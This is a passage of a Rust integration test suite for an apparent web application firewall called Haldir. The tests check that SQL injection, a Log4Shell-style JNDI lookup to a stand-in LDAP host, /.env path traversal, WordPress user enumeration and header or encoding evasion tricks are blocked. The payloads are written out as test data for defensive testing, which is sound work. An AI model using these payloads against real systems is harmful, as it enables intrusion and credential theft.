//! Haldir must inspect the request the backend will act on: raw bytes, repeated fields, header pairs
//! that disagree and paths that a URL parser rewrites must not make the two differ.

use std::net::{IpAddr, SocketAddr};
use std::sync::atomic::{AtomicU8, AtomicU64, Ordering};
use std::sync::{Arc, Mutex, OnceLock};
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use axum::Router;
use axum::body::{Body, Bytes};
use axum::http::{HeaderMap, HeaderValue, Method, Request, StatusCode, Uri};
use haldir_core::sentinel::{EVENT_FRAME_LEN, SentinelEventFrame};
use haldir_core::{
    ActorKey, CanaryEngine, CanaryId, CanaryKind, DEFAULT_HTTP_BEARER_SCOPE,
    DEFAULT_HTTP_ROUTE_SCOPE, DeploymentMode, EnforcementAction, EnforcementCommand, HaldirConfig,
    KeyRing, WafMode,
};
use haldir_enforce::{BanTable, BanVerdict};
use haldir_http::{HaldirHttpServer, HttpDeps, HttpServerConfig};
use hyper_util::rt::{TokioExecutor, TokioIo};
use sha2::{Digest, Sha256};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream, UnixListener, UnixStream};
use tokio::sync::watch;

const SQLI: &str = "id=1' UNION SELECT user,password FROM users--";
const JNDI: &str = "${jndi:ldap://e.example/a}";
const CHROME: &str = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36";

fn now_ms() -> u64 {
    SystemTime::now().duration_since(UNIX_EPOCH).expect("clock").as_millis() as u64
}

fn engine() -> CanaryEngine {
    CanaryEngine::new(KeyRing::new(1, [0x5B; 32], Vec::new()), Vec::new())
}

fn route_canary() -> String {
    engine().mint_stateless(CanaryKind::Route, CanaryId([0xE1; 8]), DEFAULT_HTTP_ROUTE_SCOPE)
}

/// A client address no earlier request in this file has used, so that bans do not carry over.
fn next_ip() -> String {
    static NEXT: AtomicU8 = AtomicU8::new(1);
    format!("198.51.100.{}", NEXT.fetch_add(1, Ordering::SeqCst))
}

#[derive(Debug)]
struct Seen {
    target: String,
    headers: HeaderMap,
    body: Bytes,
}

type SeenRequests = Arc<Mutex<Vec<Seen>>>;

async fn upstream() -> (SocketAddr, SeenRequests) {
    let seen = SeenRequests::default();
    let recorder = Arc::clone(&seen);
    let app = Router::new().fallback(move |method: Method, uri: Uri, headers: HeaderMap, body: Bytes| {
        recorder.lock().expect("lock").push(Seen { target: format!("{method} {uri}"), headers, body });
        async { "real-backend" }
    });
    let listener = TcpListener::bind("127.0.0.1:0").await.expect("bind upstream");
    let addr = listener.local_addr().expect("addr");
    tokio::spawn(async move { axum::serve(listener, app).await });
    (addr, seen)
}

struct Haldir {
    proxy: SocketAddr,
    check: SocketAddr,
    bans: Arc<BanTable>,
    seen: SeenRequests,
    _stop: watch::Sender<bool>,
}

impl Haldir {
    /// Inline in front of a recording backend, with the check listener open beside it.
    async fn start(edit: impl FnOnce(&mut HttpServerConfig)) -> Self {
        let (backend, seen) = upstream().await;
        let mut policy = HaldirConfig {
            mode: DeploymentMode::Inline,
            shadow_mode: false,
            allowlist_cidrs: Vec::new(),
            trusted_proxies: vec!["127.0.0.0/8".parse().expect("cidr")],
            ..HaldirConfig::default()
        };
        policy.http.listen_addr = "127.0.0.1:0".to_owned();
        policy.http.admin_listen_addr = "127.0.0.1:0".to_owned();
        policy.http.check_listen_addr = Some("127.0.0.1:0".to_owned());
        policy.http.upstream_url = Some(format!("http://{backend}"));
        policy.http.inject_web_canaries = false;
        policy.http.exploit_traps = true;
        policy.waf.enabled = true;
        policy.waf.mode = WafMode::Block;
        let mut config = HttpServerConfig::new(policy);
        edit(&mut config);

        let bans = Arc::new(BanTable::new(config.policy.allowlist_cidrs.clone()));
        let deps = HttpDeps {
            ban_table: Arc::clone(&bans),
            canary_engine: Arc::new(engine()),
            store: None,
            llm: None,
            ingest_secret: None,
            node_secret: [0x33; 32],
            metrics_renderer: None,
        };
        let server = HaldirHttpServer::bind(config, deps).expect("bind");
        let (proxy, check) = (server.local_addr(), server.check_addr().expect("check addr"));
        let (stop, stopped) = watch::channel(false);
        tokio::spawn(server.serve(stopped));
        Self { proxy, check, bans, seen, _stop: stop }
    }

    /// Sends `GET target` to the inline listener as a proxy at 127.0.0.1 would for `ip`.
    async fn inline(&self, ip: &str, target: &str, headers: &[&[u8]]) -> String {
        send(self.proxy, &raw_request(format!("GET {target} HTTP/1.1"), ip, headers)).await
    }

    /// Asks the check listener about the request described by `headers`.
    async fn check(&self, ip: &str, headers: &[&[u8]]) -> u16 {
        status(&send(self.check, &raw_request("GET /_haldir/check HTTP/1.1", ip, headers)).await)
    }

    fn verdict(&self, ip: &str) -> BanVerdict {
        self.bans.check(&ActorKey::Ip(ip.parse().expect("ip")), None, now_ms())
    }

    fn targets(&self) -> Vec<String> {
        self.seen.lock().expect("lock").iter().map(|s| s.target.clone()).collect()
    }

    fn header_values(&self, name: &str) -> Vec<Vec<u8>> {
        let seen = self.seen.lock().expect("lock");
        let last = seen.last().expect("the backend got a request");
        last.headers.get_all(name).iter().map(|v| v.as_bytes().to_vec()).collect()
    }
}

fn raw_request(line: impl AsRef<[u8]>, ip: &str, headers: &[&[u8]]) -> Vec<u8> {
    let mut raw = [line.as_ref(), b"\r\nHost: shop.example\r\nConnection: close\r\n"].concat();
    if !ip.is_empty() {
        raw.extend_from_slice(format!("X-Forwarded-For: {ip}\r\n").as_bytes());
    }
    for header in headers {
        raw.extend_from_slice(header);
        raw.extend_from_slice(b"\r\n");
    }
    raw.extend_from_slice(b"\r\n");
    raw
}

async fn send(addr: SocketAddr, raw: &[u8]) -> String {
    let mut stream = TcpStream::connect(addr).await.expect("connect");
    stream.write_all(raw).await.expect("write");
    let mut buf = Vec::new();
    tokio::time::timeout(Duration::from_secs(5), stream.read_to_end(&mut buf))
        .await
        .expect("response in time")
        .expect("read");
    String::from_utf8_lossy(&buf).into_owned()
}

fn status(response: &str) -> u16 {
    response.split(' ').nth(1).and_then(|s| s.parse().ok()).unwrap_or_else(|| panic!("no status: {response}"))
}

fn show(raw: &[u8]) -> String {
    String::from_utf8_lossy(raw).into_owned()
}

#[tokio::test]
async fn a_raw_byte_in_the_uri_does_not_hide_it_from_the_check() {
    let haldir = Haldir::start(|_| {}).await;
    let mut canary_uri = b"/caf\xE9/".to_vec();
    canary_uri.extend_from_slice(route_canary().as_bytes());
    let attacks: [&[u8]; 4] = [
        b"/search?q=1%27%20UNION%20SELECT%20user,password%20FROM%20users--&x=\xC3\xA9",
        b"/.env?\xFF",
        b"/.env?\xC3\xA9",
        &canary_uri,
    ];
    for name in ["X-Original-URI", "X-Forwarded-Uri"] {
        for uri in attacks {
            let header = [name.as_bytes(), b": ", uri].concat();
            assert_eq!(haldir.check(&next_ip(), &[&header]).await, 403, "{}", show(&header));
        }
        let clean = [name.as_bytes(), b": /caf\xE9/men\xC3\xB9?q=\xE8"].concat();
        assert_eq!(haldir.check(&next_ip(), &[&clean]).await, 200, "{}", show(&clean));
    }
}

#[tokio::test]
async fn a_forged_uri_header_does_not_replace_the_one_from_the_proxy() {
    let haldir = Haldir::start(|c| c.policy.waf.rate_limit_rpm = 4).await;
    let canary = format!("/admin/{}", route_canary());
    for (from_proxy, forged) in
        [("X-Forwarded-Uri", "X-Original-URI"), ("X-Original-URI", "X-Forwarded-Uri")]
    {
        for uri in ["/.env", "/s?q=1%27+UNION+SELECT+1,2,3--", canary.as_str()] {
            for forged_uri in ["/", ""] {
                let real = format!("{from_proxy}: {uri}");
                let fake = format!("{forged}: {forged_uri}");
                let code = haldir.check(&next_ip(), &[real.as_bytes(), fake.as_bytes()]).await;
                assert_eq!(code, 403, "{real} with {fake}");
            }
        }
    }
    // The bundled templates send both with one value, and a chain of proxies may set them differently
    // on purpose: that is one request for the rate limit, not two.
    let same: [&[u8]; 2] = [b"X-Original-URI: /shop", b"X-Forwarded-Uri: /shop"];
    let chain: [&[u8]; 2] = [b"X-Original-URI: /shop/bags", b"X-Forwarded-Uri: /bags"];
    for both in [same, chain] {
        let ip = next_ip();
        for n in 0..4 {
            assert_eq!(haldir.check(&ip, &both).await, 200, "request {n} of {}", show(both[0]));
        }
        assert_eq!(haldir.check(&ip, &both).await, 403, "the limit of 4 still applies");
    }
    // Static files are exempt from that limit, so a forged one must not exempt the real request.
    for (from_proxy, forged) in
        [("X-Forwarded-Uri", "X-Original-URI"), ("X-Original-URI", "X-Forwarded-Uri")]
    {
        let (real, fake) = (format!("{from_proxy}: /search?q=bags"), format!("{forged}: /a.css"));
        let (ip, mut allowed) = (next_ip(), 0);
        for _ in 0..8 {
            allowed += u32::from(haldir.check(&ip, &[real.as_bytes(), fake.as_bytes()]).await == 200);
        }
        assert_eq!(allowed, 4, "{real} with {fake}");
    }
}

#[tokio::test]
async fn a_forged_method_header_does_not_hide_a_login() {
    let haldir = Haldir::start(|c| c.policy.waf.login_attempt_limit = 3).await;
    let cases: [&[&[u8]]; 7] = [
        &[b"X-Forwarded-Method: POST", b"X-Original-Method: GET"],
        &[b"X-Forwarded-Method: POST", b"X-Original-Method: PUT"],
        &[b"X-Original-Method: POST", b"X-Forwarded-Method: GET"],
        &[b"X-Forwarded-Method: POST", b"X-Original-Method: "],
        &[b"X-Original-Method: post", b"X-Forwarded-Method: PUT"],
        &[b"X-Original-Method: POST"],
        &[b"X-Original-Method: POST", b"X-Original-Method: GET"],
    ];
    for case in cases {
        let ip = next_ip();
        let mut headers = case.to_vec();
        headers.push(b"X-Original-URI: /wp-login.php");
        let mut allowed = 0;
        for _ in 0..6 {
            allowed += u32::from(haldir.check(&ip, &headers).await == 200);
        }
        assert_eq!(allowed, 3, "{:?}", case.iter().map(|h| show(h)).collect::<Vec<_>>());
    }
    // A chain of proxies that rewrites the path: one login each time, although both URIs are checked.
    let chain: [&[u8]; 3] =
        [b"X-Original-URI: /blog/wp-login.php", b"X-Forwarded-Uri: /wp-login.php", b"X-Forwarded-Method: POST"];
    let (ip, mut allowed) = (next_ip(), 0);
    for _ in 0..6 {
        allowed += u32::from(haldir.check(&ip, &chain).await == 200);
    }
    assert_eq!(allowed, 3, "a login behind two proxies counts once");
}

#[tokio::test]
async fn bytes_outside_ascii_do_not_hide_a_header() {
    let haldir = Haldir::start(|_| {}).await;
    let mut attacks = vec![b"Cookie: id=1' UNION/*\xFF*/SELECT user,password FROM users--".to_vec()];
    for (id, tail) in [(0x71, &b"\xC3\xA9"[..]), (0x73, b"\xE9")] {
        let token =
            engine().mint_stateless(CanaryKind::BearerToken, CanaryId([id; 8]), DEFAULT_HTTP_BEARER_SCOPE);
        attacks.push([b"Cookie: ", SQLI.as_bytes(), b"; x=", tail].concat());
        attacks.push([b"User-Agent: ", JNDI.as_bytes(), tail].concat());
        attacks.push([b"Cookie: s=", token.as_bytes(), b"; x=", tail].concat());
    }
    for attack in &attacks {
        let ip = next_ip();
        haldir.inline(&ip, "/shop", &[attack]).await;
        assert_eq!(haldir.targets(), Vec::<String>::new(), "reached the backend: {}", show(attack));
        assert_ne!(haldir.verdict(&ip), BanVerdict::Allow, "no ban: {}", show(attack));
        let code = haldir.check(&next_ip(), &[b"X-Original-URI: /shop", attack]).await;
        assert_eq!(code, 403, "check: {}", show(attack));
    }

    let clean = b"Cookie: city=Forl\xC3\xAC; lang=\xE9";
    assert_eq!(status(&haldir.inline(&next_ip(), "/shop", &[clean]).await), 200);
    assert_eq!(haldir.header_values("cookie"), [b"city=Forl\xC3\xAC; lang=\xE9".to_vec()]);
    assert_eq!(haldir.check(&next_ip(), &[b"X-Original-URI: /shop", clean]).await, 200);
}

#[tokio::test]
async fn a_raw_byte_does_not_hide_a_revoked_credential_or_a_wordpress_session() {
    let haldir = Haldir::start(|c| {
        c.policy.waf.mode = WafMode::Tarpit;
        c.policy.waf.script_probe_threshold = 3;
    })
    .await;
    let token_hash: [u8; 32] = Sha256::digest(b"stolen-session-token").into();
    let revoke = EnforcementAction::RevokeCredential { canary_id: CanaryId([0x72; 8]), token_hash };
    haldir.bans.apply(&EnforcementCommand::new(revoke, None, 1, now_ms(), 600), now_ms());
    let stolen: [&[u8]; 2] = [b"X-Original-URI: /api", b"Cookie: tok=stolen-session-token; x=\xE9"];
    assert_eq!(haldir.check(&next_ip(), &stolen).await, 403);

    let ip = next_ip();
    for n in 0..8 {
        let uri = format!("X-Original-URI: /wp-admin/plugin-{n}.php");
        let session = b"Cookie: wordpress_logged_in_ab=1; city=Forl\xC3\xAC";
        assert_eq!(haldir.check(&ip, &[uri.as_bytes(), session]).await, 200, "{uri}");
    }
}

#[tokio::test]
async fn every_repeated_header_is_inspected() {
    let haldir = Haldir::start(|_| {}).await;
    let cookie_attack = format!("Cookie: {SQLI}");
    let referer_attack = format!("Referer: {JNDI}");
    let cases: [(&[u8], &[u8]); 2] = [
        (b"Cookie: a=b", cookie_attack.as_bytes()),
        (b"Referer: https://shop.example/", referer_attack.as_bytes()),
    ];
    for (harmless, attack) in cases {
        let mut headers = vec![harmless; 8];
        headers.push(attack);
        haldir.inline(&next_ip(), "/shop", &headers).await;
        assert_eq!(haldir.targets(), Vec::<String>::new(), "reached the backend: {}", show(attack));
        headers.push(b"X-Original-URI: /shop");
        assert_eq!(haldir.check(&next_ip(), &headers).await, 403, "check: {}", show(attack));
    }
}

#[tokio::test]
async fn cookies_sent_in_several_fields_reach_the_backend_as_one() {
    let haldir = Haldir::start(|_| {}).await;
    let tcp = TcpStream::connect(haldir.proxy).await.expect("connect");
    let (mut h2, conn) =
        hyper::client::conn::http2::handshake(TokioExecutor::new(), TokioIo::new(tcp)).await.expect("h2c");
    tokio::spawn(conn);
    let request = Request::get("http://shop.example/cart")
        .header("X-Forwarded-For", next_ip())
        .header("Cookie", "sid=abc")
        .header("Cookie", "theme=dark")
        .header("Cookie", HeaderValue::from_bytes(b"city=Forl\xC3\xAC").expect("value"))
        .body(Body::empty())
        .expect("request");
    assert_eq!(h2.send_request(request).await.expect("h2 response").status(), StatusCode::OK);
    assert_eq!(haldir.header_values("cookie"), ["sid=abc; theme=dark; city=Forl\u{ec}".as_bytes().to_vec()]);

    let split: [&[u8]; 2] = [b"Cookie: a=1", b"Cookie: b=\xE9"];
    assert_eq!(status(&haldir.inline(&next_ip(), "/cart", &split).await), 200);
    assert_eq!(haldir.header_values("cookie"), [b"a=1; b=\xE9".to_vec()]);
    assert_eq!(status(&haldir.inline(&next_ip(), "/cart", &[]).await), 200);
    assert_eq!(haldir.header_values("cookie"), Vec::<Vec<u8>>::new());

    // Harmless apart, an injection in the one value the backend gets.
    let pieces: [&[u8]; 2] = [b"Cookie: id=\"1' UNION/*", b"Cookie: */SELECT user,password FROM users--\""];
    let delivered = haldir.targets().len();
    haldir.inline(&next_ip(), "/cart", &pieces).await;
    assert_eq!(haldir.targets().len(), delivered, "the joined cookie was never inspected");
}

/// Counts `haldir_waf_detections_total`, the only sign of a finding in an observe-only mode.
struct DetectionCounter;

static DETECTIONS: OnceLock<Arc<AtomicU64>> = OnceLock::new();

impl metrics::Recorder for DetectionCounter {
    fn describe_counter(&self, _: metrics::KeyName, _: Option<metrics::Unit>, _: metrics::SharedString) {}
    fn describe_gauge(&self, _: metrics::KeyName, _: Option<metrics::Unit>, _: metrics::SharedString) {}
    fn describe_histogram(&self, _: metrics::KeyName, _: Option<metrics::Unit>, _: metrics::SharedString) {}
    fn register_counter(&self, key: &metrics::Key, _: &metrics::Metadata<'_>) -> metrics::Counter {
        let observed = key.labels().any(|l| l.key() == "mode" && l.value() == "detect");
        if key.name() == "haldir_waf_detections_total" && observed {
            metrics::Counter::from_arc(DETECTIONS.get_or_init(Arc::default).clone())
        } else {
            metrics::Counter::noop()
        }
    }
    fn register_gauge(&self, _: &metrics::Key, _: &metrics::Metadata<'_>) -> metrics::Gauge {
        metrics::Gauge::noop()
    }
    fn register_histogram(&self, _: &metrics::Key, _: &metrics::Metadata<'_>) -> metrics::Histogram {
        metrics::Histogram::noop()
    }
}

async fn post_in_two_halves(haldir: &Haldir, first: &str, second: &str) -> u16 {
    let mut stream = TcpStream::connect(haldir.proxy).await.expect("connect");
    let head = format!(
        "POST /api HTTP/1.1\r\nHost: shop.example\r\nConnection: close\r\nX-Forwarded-For: {}\r\n\
         Content-Type: application/json\r\nContent-Length: {}\r\n\r\n{first}",
        next_ip(),
        first.len() + second.len()
    );
    stream.write_all(head.as_bytes()).await.expect("first half");
    tokio::time::sleep(Duration::from_millis(900)).await;
    let _ = stream.write_all(second.as_bytes()).await;
    let mut buf = Vec::new();
    let _ = tokio::time::timeout(Duration::from_secs(5), stream.read_to_end(&mut buf)).await;
    status(&String::from_utf8_lossy(&buf))
}

#[tokio::test]
async fn a_slow_body_is_refused_only_where_the_waf_enforces() {
    let _ = metrics::set_global_recorder(DetectionCounter);
    for (mode, shadow, expected) in [
        (WafMode::Detect, false, 200),
        (WafMode::Block, true, 200),
        (WafMode::Block, false, 408),
        (WafMode::Tarpit, false, 408),
    ] {
        let haldir = Haldir::start(|c| {
            c.body_read_timeout = Duration::from_millis(300);
            c.policy.waf.mode = mode;
            c.policy.shadow_mode = shadow;
        })
        .await;
        let code = post_in_two_halves(&haldir, r#"{"a":"first","#, r#""b":"second"}"#).await;
        assert_eq!(code, expected, "{mode:?} shadow={shadow}");
        let bodies: Vec<_> = haldir.seen.lock().expect("lock").iter().map(|s| s.body.clone()).collect();
        if expected == 200 {
            assert_eq!(bodies, [r#"{"a":"first","b":"second"}"#], "{mode:?} shadow={shadow}");

            let before = DETECTIONS.get_or_init(Arc::default).load(Ordering::SeqCst);
            let sqli = r#"{"a":"1' UNION SELECT user,password FROM users--","#;
            assert_eq!(post_in_two_halves(&haldir, sqli, r#""b":"second"}"#).await, 200);
            let after = DETECTIONS.get_or_init(Arc::default).load(Ordering::SeqCst);
            assert_eq!(after, before + 1, "the part that arrived in time must still be inspected");
        } else {
            assert!(bodies.is_empty(), "{mode:?} shadow={shadow}");
        }
    }
}

#[tokio::test]
async fn http10_from_a_trusted_proxy_says_nothing_about_the_browser() {
    let user_agent = format!("User-Agent: {CHROME}");
    let browser: [&[u8]; 3] =
        [user_agent.as_bytes(), b"Accept: text/html", b"Accept-Language: it-IT,it;q=0.9"];

    let behind_proxy = Haldir::start(|_| {}).await;
    let ip = next_ip();
    let mut check_headers = browser.to_vec();
    check_headers.push(b"X-Original-URI: /shop");
    let answer =
        send(behind_proxy.check, &raw_request("GET /_haldir/check HTTP/1.0", &ip, &check_headers)).await;
    assert_eq!(status(&answer), 200, "{answer}");
    let answer = send(behind_proxy.proxy, &raw_request("GET /shop HTTP/1.0", &ip, &browser)).await;
    assert_eq!(status(&answer), 200, "{answer}");
    assert_eq!(behind_proxy.targets(), ["GET /shop"]);
    assert_eq!(behind_proxy.verdict(&ip), BanVerdict::Allow);

    let direct = Haldir::start(|c| c.policy.trusted_proxies = Vec::new()).await;
    // A check always comes from a proxy, even from one that `trusted_proxies` does not list.
    let answer = send(direct.check, &raw_request("GET /_haldir/check HTTP/1.0", "", &browser)).await;
    assert_eq!(status(&answer), 200, "{answer}");
    let answer = send(direct.proxy, &raw_request("GET /shop HTTP/1.0", "", &browser)).await;
    assert_eq!(status(&answer), 403, "a real browser never speaks HTTP/1.0 itself: {answer}");
    assert_eq!(direct.targets(), Vec::<String>::new());
}

#[tokio::test]
async fn the_wp_users_decoy_sees_the_route_wordpress_sees() {
    let haldir = Haldir::start(|c| c.policy.http.wp_users_decoy = true).await;
    let spellings = [
        "/wp-json/wp/v2/users",
        "/wp-json/./wp/v2/users",
        "/x/../wp-json/wp/v2/users/",
        "//wp-json/wp/v2/users",
        "/wp-json/wp/v2/%75sers?per_page=100",
        "/?rest_route=/wp/v2/users",
        "/?rest_route=/wp/v2/users/1",
        "/?rest_route=%2Fwp%2Fv2%2Fusers",
        "/?a=1&rest_route=/wp/v2/%75sers",
        "/index.php?rest_route=%2fwp/v2/users/",
        "/?rest%5Froute=/wp/v2/users",
    ];
    for uri in spellings {
        let answer = haldir.inline(&next_ip(), uri, &[]).await;
        assert!(answer.contains("\\/author\\/"), "{uri}: {answer}");
        assert_eq!(haldir.targets(), Vec::<String>::new(), "{uri}");
        let header = format!("X-Original-URI: {uri}");
        assert_eq!(haldir.check(&next_ip(), &[header.as_bytes()]).await, 403, "{uri}");
    }
    let session: &[&[u8]] = &[b"Cookie: wordpress_logged_in_ab=\xE9"];
    for (uri, headers) in [
        ("/wp-json/./wp/v2/users", session),
        ("/?rest_route=/wp/v2/%75sers", session),
        ("/?rest_route=/wp/v2/usersettings", &[]),
        ("/wp-json/wp/v2/posts", &[]),
    ] {
        let answer = haldir.inline(&next_ip(), uri, headers).await;
        assert!(answer.contains("real-backend"), "{uri}: {answer}");
    }
}

#[tokio::test]
async fn raw_bytes_in_x_forwarded_for_keep_the_address_the_proxy_appended() {
    let haldir = Haldir::start(|c| {
        c.policy.allowlist_cidrs = vec!["127.0.0.0/8".parse().expect("cidr")];
    })
    .await;
    assert_eq!(
        status(&haldir.inline("", "/shop", &[b"X-Forwarded-For: \xFF\xFE, 203.0.113.9"]).await),
        200
    );
    assert_eq!(haldir.header_values("x-forwarded-for"), [b"203.0.113.9".to_vec()]);

    let attack = "/s?q=1%27+UNION+SELECT+user,password+FROM+users--";
    let answer = haldir.inline("", attack, &[b"X-Forwarded-For: \xC3\xA9, 203.0.113.10"]).await;
    assert_eq!(status(&answer), 403, "{answer}");
    assert_eq!(haldir.targets(), ["GET /shop"]);
    assert_eq!(haldir.verdict("203.0.113.10"), BanVerdict::Drop);
}

#[tokio::test]
async fn a_backslash_in_the_path_is_refused_because_the_backend_would_see_a_slash() {
    let haldir = Haldir::start(|_| {}).await;
    for line in [r"GET /.\.env HTTP/1.1", r"GET /x\..\.env HTTP/1.1", r"POST /.\wp-login.php HTTP/1.1"] {
        let raw = raw_request(line, &next_ip(), &[b"Content-Length: 0"]);
        let answer = send(haldir.proxy, &raw).await;
        assert_ne!(status(&answer), 200, "{line}: {answer}");
        assert_eq!(haldir.targets(), Vec::<String>::new(), "{line}");
    }
    for uri in ["/a%5cb", r"/a?x=\y"] {
        assert_eq!(status(&haldir.inline(&next_ip(), uri, &[]).await), 200, "{uri}");
        assert_eq!(haldir.targets().last().map(String::as_str), Some(format!("GET {uri}").as_str()));
    }
}

#[tokio::test]
async fn a_path_that_was_not_normalised_is_not_rewritten_for_the_backend() {
    let haldir = Haldir::start(|c| c.policy.http.wp_users_decoy = true).await;
    // Invalid UTF-8, an invalid escape and too many bytes: inspection gives up on all three.
    let long = "a".repeat(9000);
    for uri in [
        "/%FF/../wp-json/wp/v2/users",
        "/%FF/%2e%2e/wp-json/wp/v2/users",
        "/%zz/../wp-json/wp/v2/users",
        &format!("/{long}/../.env"),
    ] {
        assert_eq!(status(&haldir.inline(&next_ip(), uri, &[]).await), 400, "{uri}");
        assert_eq!(haldir.targets(), Vec::<String>::new(), "{uri}");
    }
    for uri in ["/%FF/men%C3%B9", "/50%/a..b", "/50%/x/", &format!("/{long}/x")] {
        assert_eq!(status(&haldir.inline(&next_ip(), uri, &[]).await), 200, "{uri}");
        assert_eq!(haldir.targets().last(), Some(&format!("GET {uri}")));
    }
    let resolved = haldir.inline(&next_ip(), "/shop/../bags", &[]).await;
    assert_eq!(status(&resolved), 200, "a path that was inspected in its resolved form still passes");
    assert_eq!(haldir.targets().last().map(String::as_str), Some("GET /bags"));
}

/// The inline proxy already refuses these. The check endpoint reported them as clean although its
/// traps read only the first 8 KiB, and the backend resolves the rest to `/.env`.
#[tokio::test]
async fn a_check_refuses_a_path_that_it_cannot_normalise_but_the_backend_resolves() {
    let haldir = Haldir::start(|_| {}).await;
    let long = "a".repeat(9000);
    for uri in [
        format!("/{long}/../.env"),
        format!("/{long}/./../.env"),
        format!("/{long}/%2E%2e/.env"),
        format!("/{long}%2f%2e.%2F.env"),
        format!("/{long}/%252e%252e/.env"),
        format!("/{long}/..;x=1/.env"),
        format!(r"/{long}\..\.env"),
        format!("/;{long}/.env"),
        format!("{}.env", "/".repeat(9000)),
        "/%FF/../reports".to_owned(),
    ] {
        for name in ["X-Original-URI", "X-Forwarded-Uri"] {
            let ip = next_ip();
            let header = format!("{name}: {uri}");
            assert_eq!(haldir.check(&ip, &[header.as_bytes()]).await, 400, "{name} {}", uri.replace(&long, "<long>"));
            assert_eq!(haldir.verdict(&ip), BanVerdict::Allow, "an unreadable path is no proof of an attack");
        }
        let both = [b"X-Original-URI: /shop".as_slice(), &format!("X-Forwarded-Uri: {uri}").into_bytes()].map(<[u8]>::to_vec);
        let status = haldir.check(&next_ip(), &both.each_ref().map(Vec::as_slice)).await;
        assert_eq!(status, 400, "second header {}", uri.replace(&long, "<long>"));
    }
    for uri in [
        "/%FF/men%C3%B9", "/50%/a..b", "/50%/x/", "/shop/../bags", "/shop///bags",
        &format!("/{long}/x"), &format!("/{long}/x..y/...;a=1"), &format!("/img/{long}/https://cdn.example/a.png"),
    ] {
        let header = format!("X-Original-URI: {uri}");
        assert_eq!(haldir.check(&next_ip(), &[header.as_bytes()]).await, 200, "{}", uri.replace(&long, "<long>"));
    }
}

/// Everything behind the first 8 KiB of a query used to be passed on unread.
#[tokio::test]
async fn a_long_parameter_does_not_hide_the_ones_behind_it() {
    for (traps, attack) in [(false, "id=1'+or+1=1--+"), (true, "u=$%7Bjndi:ldap://e.example/a%7D")] {
        let haldir = Haldir::start(|c| c.policy.http.exploit_traps = traps).await;
        for pad in [9_000, 60_000] {
            let uri = format!("/search?pad={}&{attack}", "a".repeat(pad));
            let ip = next_ip();
            haldir.inline(&ip, &uri, &[]).await;
            assert_eq!(haldir.targets(), Vec::<String>::new(), "inline {pad} {attack}");
            assert_ne!(haldir.verdict(&ip), BanVerdict::Allow, "inline {pad} {attack}");
            for name in ["X-Original-URI", "X-Forwarded-Uri"] {
                let ip = next_ip();
                assert_eq!(haldir.check(&ip, &[format!("{name}: {uri}").as_bytes()]).await, 403, "{name} {pad} {attack}");
                assert_ne!(haldir.verdict(&ip), BanVerdict::Allow, "{name} {pad} {attack}");
            }
            let clean = format!("/search?pad={}&id=1", "a".repeat(pad));
            assert_eq!(status(&haldir.inline(&next_ip(), &clean, &[]).await), 200, "inline {pad}");
            assert_eq!(haldir.targets(), [format!("GET {clean}")], "inline {pad}");
            haldir.seen.lock().expect("lock").clear();
            assert_eq!(haldir.check(&next_ip(), &[format!("X-Original-URI: {clean}").as_bytes()]).await, 200, "{pad}");
        }
    }
}

/// A proxy can ask about a longer address than the inline listener accepts. What nobody read is not
/// clean, but it is no proof of an attack either.
#[tokio::test]
async fn a_check_refuses_an_address_that_it_cannot_read_to_the_end() {
    let uri = format!("X-Original-URI: /search?pad={}&id=1'+or+1=1--+", "a".repeat(70_000));
    let refused = |edit: fn(&mut HttpServerConfig)| {
        let uri = uri.clone();
        async move {
            let (haldir, ip) = (Haldir::start(edit).await, next_ip());
            let answer = haldir.check(&ip, &[uri.as_bytes()]).await;
            assert_eq!(haldir.verdict(&ip), BanVerdict::Allow);
            answer
        }
    };
    assert_eq!(refused(|_| {}).await, 400);
    assert_eq!(refused(|c| c.policy.waf.enabled = false).await, 400, "the traps would have read it");
    assert_eq!(refused(|c| c.policy.http.exploit_traps = false).await, 400);
    // Nothing is refused where nothing would be blocked.
    assert_eq!(refused(|c| c.policy.shadow_mode = true).await, 200);
    assert_eq!(refused(|c| {
        c.policy.http.exploit_traps = false;
        c.policy.waf.mode = WafMode::Detect;
    }).await, 200);
    assert_eq!(refused(|c| {
        c.policy.http.exploit_traps = false;
        c.policy.waf.enabled = false;
    }).await, 200);
    assert_eq!(refused(|c| c.policy.allowlist_cidrs = vec!["198.51.100.0/24".parse().expect("cidr")]).await, 200);
}

/// Bytes an attacker may add to a value: nothing, Latin-1, UTF-8 and a byte valid in neither.
const TAILS: [&[u8]; 4] = [b"", b"\xE9", b"\xC3\xA9", b"\xFF"];

/// One request, and every way it is dressed up in to get past a layer.
struct Probe {
    layer: &'static str,
    uri: String,
    /// The header that carries the attack, with a harmless value of the same header.
    header: Option<(&'static str, String, &'static str)>,
}

struct Disguised {
    uri: Vec<u8>,
    headers: Vec<Vec<u8>>,
}

impl Probe {
    fn in_uri(layer: &'static str, uri: impl Into<String>) -> Self {
        Self { layer, uri: uri.into(), header: None }
    }

    fn in_header(layer: &'static str, name: &'static str, value: impl Into<String>, harmless: &'static str) -> Self {
        Self { layer, uri: "/shop".to_owned(), header: Some((name, value.into(), harmless)) }
    }

    fn disguises(&self) -> Vec<Disguised> {
        let mut all = Vec::new();
        for tail in TAILS {
            let Some((name, value, harmless)) = &self.header else {
                let join: &[u8] = if self.uri.contains('?') { b"&x=" } else { b"?x=" };
                let uri = if tail.is_empty() {
                    self.uri.clone().into_bytes()
                } else {
                    [self.uri.as_bytes(), join, tail].concat()
                };
                all.push(Disguised { uri, headers: Vec::new() });
                continue;
            };
            let carrier = [name.as_bytes(), b": ", value.as_bytes(), b" ", tail].concat();
            let decoy = format!("{name}: {harmless}").into_bytes();
            for (before, after) in [(0, 0), (1, 0), (0, 1), (9, 1)] {
                let mut headers = vec![decoy.clone(); before];
                headers.push(carrier.clone());
                headers.extend(vec![decoy.clone(); after]);
                all.push(Disguised { uri: self.uri.clone().into_bytes(), headers });
            }
        }
        all
    }
}

/// The ways a proxy, or a visitor behind it, can state the URI: `None` stands for the real one.
const URI_FIELDS: [&[(&str, Option<&str>)]; 8] = [
    &[("X-Original-URI", None)],
    &[("X-Forwarded-Uri", None)],
    &[("X-Original-URI", Some("/shop")), ("X-Forwarded-Uri", None)],
    &[("X-Original-URI", None), ("X-Forwarded-Uri", Some("/shop"))],
    &[("X-Original-URI", Some("/shop")), ("X-Original-URI", None)],
    &[("X-Original-URI", None), ("X-Original-URI", Some("/shop"))],
